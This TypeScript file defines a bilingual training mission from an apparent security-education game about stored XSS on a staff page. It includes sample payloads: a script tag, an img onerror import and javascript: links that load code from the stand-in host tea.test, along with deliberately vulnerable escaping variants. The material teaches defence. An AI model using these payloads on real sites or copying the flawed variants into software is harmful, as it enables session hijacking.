import { yasen } from '../cities/yasen';
import { cookies, json, notFound, text } from '../net/http';
import type { Mission } from '../missions/types';
import { axisOf, denied, form, found, need, nightOf, shut, UA, visitor } from './people';
import { logged, type Stage } from './stage';
import type { Visitor } from './types';

const DESK = 'http://desk.yasen.test';
const SIDS: Record<string, string> = { 'sid=li-30': 'liftman', 'sid=ze-44': 'zoya' };

const lift = visitor('10.0.4.52', UA.desk, 'lift');
const zoya = visitor('10.0.4.53', UA.desk, 'zoya');
const thief = visitor('192.0.2.118', UA.desk, 'thief');

const route = ['S0', 'M-25', 'M-26', 'M-27', 'M-21', 'M-20', 'M-19', 'M-13', 'W2'];
const open = (s: Stage, who: Visitor, path: string, sid = '', tag?: string) => s.send(who, 'GET', `${DESK}${path}`, { headers: sid ? { cookie: sid } : {}, tag });
const turn = (s: Stage, who: Visitor, sid: string, page: string, id: string, phase: string, tag?: string) =>
  s.send(who, 'POST', `${DESK}/phase`, { headers: { cookie: sid, referer: page }, body: JSON.stringify({ signal: id, phase }), tag });
/** Asks for a page that is not there, and leaves a card of his own choice. */
const knock = (s: Stage, ua: string, from: string, tag?: string) => s.send({ ...thief, ua }, 'GET', `${DESK}/old-map`, { headers: from ? { referer: from } : {}, tag });

const SCRIPT = '<script src=//tea.test/a.js></script>';
const IMAGE = '<img src=x onerror=import("//tea.test/a.js")>';
const QUOTE = 'Firefox" onmouseover="import(`//tea.test/a.js`)';

/** What the browser of the operator makes of the page: does somebody else’s program run in it? */
const runs = (html: string) => /<script[^>]*src=|<img[^>]*onerror=|title="[^"]*" onmouseover=/i.test(html);
const clicked = (html: string) => /<a href="\s*javascript:/i.test(html);

const raid = (ua: string, from: string) => (s: Stage) => {
  knock(s, ua, from);
  s.now += 60;
  const html = open(s, lift, '/visitors', 'sid=li-30').body;
  return runs(html) || clicked(html) ? (id: string, axis: string) => void turn(s, lift, 'sid=li-30', '/visitors', id, axis) : false;
};

export const tearoom: Mission = {
  id: 'tearoom',
  title: { en: 'While the kettle was on', ru: 'Пока закипал чайник' },
  weakness: { name: { en: 'Stored XSS in a page for the staff', ru: 'Хранимая XSS на служебной странице' }, cwe: 79 },
  brief: {
    en: 'The lift man of Yasen fills in at the signal desk on Saturdays. At a quarter past two seven lights were switched from his own computer, in his own session. He sat in front of it all the time. Both his hands were busy with a teapot, and there is a photograph of it.',
    ru: 'Лифтёр в Ясене по субботам подменяет диспетчера. В четверть третьего семь светофоров переключили с компьютера лифтёра и под его именем. Компьютер всё это время стоял прямо перед ним. Обе руки были заняты чайником, есть фотография.',
  },
  known: [
    { en: 'Signals: the last word of a line is the page on which the button was pressed', ru: 'Светофоры: в конце строки стоит страница, на которой нажали кнопку' },
    { en: 'The page /visitors shows the staff who has asked for pages that do not exist: with which browser, and from which site', ru: 'Страница /visitors показывает сотрудникам, кто просил несуществующие страницы, каким браузером и с какого сайта' },
    { en: 'The staff do use it: they look at the browsers, and they click the sites to see who sends people to a dead page', ru: 'Ей и правда пользуются: смотрят на браузеры и ходят по ссылкам, чтобы узнать, кто отправляет людей на мёртвую страницу' },
  ],
  hints: [
    { en: 'Buttons for lights are on /map. Was every light switched there?', ru: 'Кнопки светофоров есть на странице /map. Всё ли переключали оттуда?', done: found(1) },
    { en: 'Something happened in that browser a few seconds before. It had opened a page.', ru: 'За несколько секунд до этого в браузере что-то произошло: он открыл страницу.', done: found(2) },
    { en: 'The page shows what visitors have left behind. Unfold the 404s before that minute: one browser has a very strange name.', ru: 'Страница показывает то, что оставили посетители. Разверни ответы 404 до этой минуты: у одного браузера очень странное имя.', done: found(3) },
    { en: 'He checked first whether the page takes marks for letters or for commands. Same address, half an hour before.', ru: 'Сначала он проверил, примет ли страница знаки за буквы или за команды. Тот же адрес, на полчаса раньше.', done: found(4) },
    {
      en: 'The name of the browser lands in two places: between the tags and inside an attribute in quotes. Both have to stay text. The link is another story: it is harmless as text and comes alive when it is clicked, and there are several ways to spell its beginning.',
      ru: 'Имя браузера попадает в два места: между тегами и внутрь атрибута в кавычках. В обоих оно должно остаться текстом. Со ссылкой другая история: как текст она безобидна, а оживает от нажатия, и её начало можно написать по-разному.',
      done: shut,
    },
  ],
  site: nightOf(yasen),
  route,
  from: { kind: 'garage', name: { en: 'Lift works', ru: 'Лифтовый завод' } },
  to: { kind: 'hotel', name: { en: 'Hotel Aspen', ru: 'Гостиница «Осина»' } },
  seed: 11,
  lesson: {
    en: 'Everything that comes with a request is written by the visitor, and the name of the browser is no exception. When it is shown on a page it has to be escaped for the place it lands in: < and > between tags, quotes as well inside an attribute. In a link the beginning decides, so only http and https may pass. And the pages for the staff need more care than the others: behind them sits somebody with rights.',
    ru: 'Всё, что приходит с запросом, пишет посетитель, и имя браузера не исключение. На странице его экранируют с учётом места: между тегами это < и >, а внутри атрибута ещё и кавычки. В ссылке всё решает начало, поэтому пропускать можно только http и https. Служебным страницам нужно больше внимания, чем остальным: за ними сидит человек с правами.',
  },
  create: () => ({ hosts: {} }),
  case: {
    level: 3,
    logs: [
      { id: 'signals', name: { en: 'Signals', ru: 'Светофоры' } },
      { id: 'access', name: { en: 'Web server', ru: 'Веб-сервер' } },
    ],
    questions: [
      {
        ask: { en: 'Which was the first light that nobody pressed a button for?', ru: 'Какой светофор первым переключился без нажатия кнопки?' },
        log: 'signals',
        right: ['first'],
        wrong: {
          more: { en: 'No button here either, but it was not the first.', ru: 'Кнопку тоже никто не нажимал, но этот не первый.' },
          lift: { en: 'The lift man at work: pressed on /map.', ru: 'Это лифтёр за работой: нажато на /map.' },
          '*': { en: 'Zoya, who helps out: pressed on /map.', ru: 'Это Зоя, она помогает: нажато на /map.' },
        },
        told: { en: 'the orders came from the page /visitors, which has no buttons', ru: 'команды шли со страницы /visitors, где кнопок нет' },
      },
      {
        ask: { en: 'What did that browser do right before? Find the request that set it off.', ru: 'Что этот браузер сделал прямо перед этим? Найди запрос, с которого всё началось.' },
        log: 'access',
        right: ['opened'],
        wrong: {
          peek: { en: 'The same page, but at that time it was still harmless.', ru: 'Страница та же, но тогда она ещё была безобидной.' },
          first: { en: 'This is already the result.', ru: 'Это уже итог.' },
          more: { en: 'This is already the result.', ru: 'Это уже итог.' },
          lift: { en: 'The right browser at its usual work.', ru: 'Браузер тот, но занят он обычной работой.' },
          plant: { en: 'Another browser. But remember this line.', ru: 'Браузер другой. Но строку запомни.' },
          '*': { en: 'This is another browser.', ru: 'Это другой браузер.' },
        },
        told: { en: 'the lift man only opened the list of visitors', ru: 'лифтёр всего лишь открыл список посетителей' },
      },
      {
        ask: { en: 'Which visitor brought the program onto that page?', ru: 'Кто из посетителей принёс на эту страницу программу?' },
        log: 'access',
        right: ['plant'],
        wrong: {
          trial: { en: 'The same one, but here it is only bold letters.', ru: 'Он же, но здесь это просто жирные буквы.' },
          lost: { en: 'Somebody who really got lost. An ordinary browser.', ru: 'Этот и правда заблудился. Браузер обычный.' },
          '*': { en: 'Unfold the line: the name of the browser is an ordinary one.', ru: 'Разверни строку: имя у браузера обычное.' },
        },
        told: { en: 'the program stood where the name of the browser belongs', ru: 'программа стояла там, где пишут имя браузера' },
      },
      {
        ask: { en: 'And where did he try out whether the page would swallow it?', ru: 'А где он проверял, проглотит ли это страница?' },
        log: 'access',
        right: ['trial'],
        wrong: {
          plant: { en: 'By now he is sure.', ru: 'Здесь он уже уверен.' },
          lost: { en: 'Somebody who really got lost. An ordinary browser.', ru: 'Этот и правда заблудился. Браузер обычный.' },
          '*': { en: 'Unfold the line: the name of the browser is an ordinary one.', ru: 'Разверни строку: имя у браузера обычное.' },
        },
        told: { en: 'half an hour before it was a harmless <b>', ru: 'за полчаса до этого там было безобидное <b>' },
      },
    ],
    file: 'visitors.js',
    code: [
      `const esc = (s) => s.replace(/[<>]/g, (c) => ({ '<': '&lt;', '>': '&gt;' })[c])
const row = ({ ua, from }) => {`,
      {
        id: 'agent',
        variants: [
          { code: '  const browser = `<td title="${ua}">${ua}</td>`', why: { en: 'What the visitor has written becomes part of the page.', ru: 'Что посетитель написал, то и становится частью страницы.' } },
          {
            code: `  const clean = ua.replace(/<\\/?script[^>]*>/gi, '')
  const browser = \`<td title="\${clean}">\${clean}</td>\``,
            why: { en: 'A program does not need <script>. A picture that fails to load is enough.', ru: 'Программе не нужен <script>. Достаточно картинки, которая не загрузилась.' },
          },
          { code: '  const browser = `<td title="${esc(ua)}">${esc(ua)}</td>`', why: { en: 'Fine between the tags. Inside title a quotation mark ends the attribute, and what follows is a new one.', ru: 'Между тегами хорошо. Но внутри title кавычка закрывает атрибут, и дальше начинается новый.' } },
          {
            code: `  const safe = esc(ua).replaceAll('"', '&quot;')
  const browser = \`<td title="\${safe}">\${safe}</td>\``,
            why: { en: 'Neither tags nor quotes: it stays text in both places.', ru: 'Ни тегов, ни кавычек: в обоих местах это остаётся текстом.' },
          },
          { code: "  const browser = '<td></td>'", why: { en: 'Nothing can go wrong in an empty column. Nor can anybody read it.', ru: 'В пустом столбце ничего не случится. Но и прочитать в нём нечего.' } },
        ],
      },
      `  const site = esc(from).replaceAll('"', '&quot;')`,
      {
        id: 'site',
        variants: [
          { code: '  return `<tr>${browser}<td><a href="${site}">${site}</a></td></tr>`', why: { en: 'A link may begin with javascript: and then a click runs it here, on the page of the staff.', ru: 'Ссылка может начинаться с javascript: и тогда нажатие запускает её прямо здесь, на служебной странице.' } },
          {
            code: `  if (site.startsWith('javascript:')) return ''
  return \`<tr>\${browser}<td><a href="\${site}">\${site}</a></td></tr>\``,
            why: { en: 'Browsers do not care about capitals: JavaScript: works as well.', ru: 'Браузеру всё равно, большие буквы или маленькие: JavaScript: тоже работает.' },
          },
          {
            code: `  const link = /^https?:\\/\\//i.test(site) ? \`<a href="\${site}">\${site}</a>\` : site
  return \`<tr>\${browser}<td>\${link}</td></tr>\``,
            why: { en: 'Only what begins with http or https becomes a link.', ru: 'Ссылкой становится только то, что начинается с http или https.' },
          },
          { code: '  return `<tr>${browser}<td>${site}</td></tr>`', why: { en: 'Nothing to click, nothing to fear. But the staff follow these links every day.', ru: 'Нажимать не на что, бояться нечего. Но сотрудники каждый день ходят по этим ссылкам.' } },
        ],
      },
      '}',
    ],
    check: {
      kind: 'bench',
      text: {
        en: 'The stranger will not come back: the photograph with the teapot is in every newspaper. So the lift man has carried the computer into the lift, and there, between two floors, all the strange visitors are played back to it.',
        ru: 'Второй раз он не придёт: фотография с чайником обошла все газеты. Поэтому лифтёр занёс компьютер в лифт, и там, между этажами, ему показывают всех странных посетителей по очереди.',
      },
    },
    waves: [
      { name: { en: 'A browser called <script>', ru: 'Браузер по имени <script>' }, run: raid(SCRIPT, '') },
      { name: { en: 'A picture that cannot be loaded', ru: 'Картинка, которая не загрузится' }, run: raid(IMAGE, '') },
      { name: { en: 'A quotation mark in the name of the browser', ru: 'Кавычка в имени браузера' }, run: raid(QUOTE, '') },
      { name: { en: 'A link that begins with javascript:', ru: 'Ссылка, которая начинается с javascript:' }, run: raid(UA.desk, 'javascript:import("//tea.test/a.js")') },
      { name: { en: 'The same with a capital letter', ru: 'То же самое с большой буквы' }, run: raid(UA.desk, 'JavaScript:import("//tea.test/a.js")') },
    ],
    guests: [
      {
        name: { en: 'Zoya looks up with which browsers people get lost', ru: 'Зоя смотрит, с какими браузерами люди теряются' },
        works: (s) => {
          knock(s, UA.phone, '');
          return open(s, zoya, '/visitors', 'sid=ze-44').body.includes('Android 15');
        },
        broken: { en: 'the column is empty', ru: 'столбец пустой' },
      },
      {
        name: { en: 'Zoya clicks the site that sends people to a dead page', ru: 'Зоя открывает сайт, который ведёт на мёртвую страницу' },
        works: (s) => {
          knock(s, UA.phone, 'https://clocks.test/links');
          return open(s, zoya, '/visitors', 'sid=ze-44').body.includes('<a href="https://clocks.test/links"');
        },
        broken: { en: 'there is nothing to click', ru: 'нажать не на что' },
      },
    ],
    hosts: (patch, s) => {
      const lost: { ua: string; from: string }[] = [];
      const esc = (x: string) => x.replace(/</g, '&lt;').replace(/>/g, '&gt;');
      const row = ({ ua, from }: (typeof lost)[number]) => {
        const how = patch.agent ?? 0;
        const name = [ua, ua.replace(/<\/?script[^>]*>/gi, ''), esc(ua), esc(ua).replaceAll('"', '&quot;'), ''][how];
        const site = esc(from).replaceAll('"', '&quot;');
        if (patch.site === 1 && site.startsWith('javascript:')) return '';
        const link = patch.site === 3 || (patch.site === 2 && !/^https?:\/\//i.test(site)) ? site : `<a href="${site}">${site}</a>`;
        return `<tr>${how === 4 ? '<td></td>' : `<td title="${name}">${name}</td>`}<td>${link}</td></tr>`;
      };
      return {
        'desk.yasen.test': logged(s, 'access', (req, ctx) => {
          const who = SIDS[`sid=${cookies(req).sid}`];
          if (req.path === '/map' || req.path === '/') return text(200, 'map');
          if (req.path === '/visitors') return who ? text(200, lost.map(row).join('')) : need('a login');
          if (req.path !== '/phase') {
            lost.push({ ua: req.ua, from: req.headers.referer ?? '' });
            return notFound();
          }
          if (!who) return denied('operators only');
          const { signal, phase } = form(req);
          // The server sees the right session. Which page has sent the order, it only writes down.
          if (!ctx.has(String(signal))) return json(400, { error: 'no such light' });
          const res = ctx.force(String(signal), phase as 'NS') ? json(200, { ok: true }) : json(409, {});
          s.log('signals', `${signal} ${phase} by ${who} ${req.ip} on ${req.headers.referer}`);
          return res;
        }),
      };
    },
    evening(s) {
      s.every('01:22:00', '02:13:00', 190, (i) => turn(s, lift, 'sid=li-30', '/map', s.pick(s.ids), axisOf(i)));
      s.every('02:20:00', '02:45:00', 190, (i) => turn(s, lift, 'sid=li-30', '/map', s.pick(s.ids), axisOf(i)));
      s.every('01:24:00', '02:45:00', 310, (i) => turn(s, zoya, 'sid=ze-44', '/map', s.pick(s.ids), axisOf(i)));
      for (const time of ['01:30:20', '01:52:41']) s.at(time, () => open(s, lift, '/visitors', 'sid=li-30', 'peek'));
      for (const time of ['01:37:09', '02:01:30']) s.at(time, () => open(s, zoya, '/visitors', 'sid=ze-44'));
      s.every('01:21:00', '02:45:00', 75, () => open(s, visitor(`198.51.100.${10 + Math.floor(s.rnd() * 90)}`, s.pick([UA.desk, UA.phone]), 'reader'), s.pick(['/', '/map'])));
      const dead = ['/old-map', '/mpa', '/map.html', '/tram/12', '/favicon.ico'];
      s.every('01:22:30', '02:45:00', 260, () => s.send(visitor(`198.51.100.${10 + Math.floor(s.rnd() * 90)}`, s.pick([UA.desk, UA.phone]), 'lost'), 'GET', `${DESK}${s.pick(dead)}`, { headers: { referer: 'https://clocks.test/links' } }));
      s.at('01:35:48', () => knock(s, 'Firefox <b>133</b>', '', 'trial'));
      s.at('02:06:13', () => knock(s, IMAGE, '', 'plant'));
      s.at('02:14:56', () => open(s, lift, '/visitors', 'sid=li-30', 'opened'));
      route.slice(1, -1).forEach((id, k) => s.at(`02:15:${String(1 + k * 6).padStart(2, '0')}`, () => turn(s, lift, 'sid=li-30', '/visitors', id, k % 2 ? 'NS' : 'EW', k ? 'more' : 'first')));
    },
  },
};
